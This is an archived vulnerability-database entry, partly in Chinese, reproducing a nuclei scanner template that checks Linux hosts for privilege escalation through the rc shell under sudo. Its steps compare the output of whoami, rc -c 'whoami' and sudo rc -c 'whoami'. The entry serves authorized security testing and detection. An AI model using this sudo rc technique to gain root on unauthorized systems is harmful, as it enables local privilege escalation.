---
title: 'privesc-rc: RC - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: RC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rc.yaml
biupoc_url: https://poc.biu.life/ti/bd_ZXEJu5OUC1gHflguMwgFxgs12JDU9IzJGkXVYiSlB6KOzRWWlKYUyowCmyq3jcuuADSnWTof7LUha
references:
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# privesc-rc: RC - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bd_ZXEJu5OUC1gHflguMwgFxgs12JDU9IzJGkXVYiSlB6KOzRWWlKYUyowCmyq3jcuuADSnWTof7LUha) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：RC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

the rc command is a shell command interpreter that is used to execute commands and scripts. It is commonly used for scripting and automation tasks, and it provides a set of built-in commands and features for interacting with the system.

## PoC

```yaml
id: privesc-rc

info:
  name: RC - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    the rc command is a shell command interpreter that is used to execute commands and scripts. It is commonly used for scripting and automation tasks, and it provides a set of built-in commands and features for interacting with the system.
  reference:
    - https://gtfobins.github.io/gtfobins/rc/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,rc,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      rc -c 'whoami'

  - engine:
      - sh
      - bash
    source: |
      sudo rc -c 'whoami'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 490a0046304402205c7d02abe92e04ceeeb78dae4e4c4f8a408c6d5d2d77cbc0d883ac4ae78846ff022062edc4469dc88b413511c77865f4d51b8174d1ad0be9e41f03f6b32438d9ff08:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-rc-rc-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-rc-rc-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-rc.yaml
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
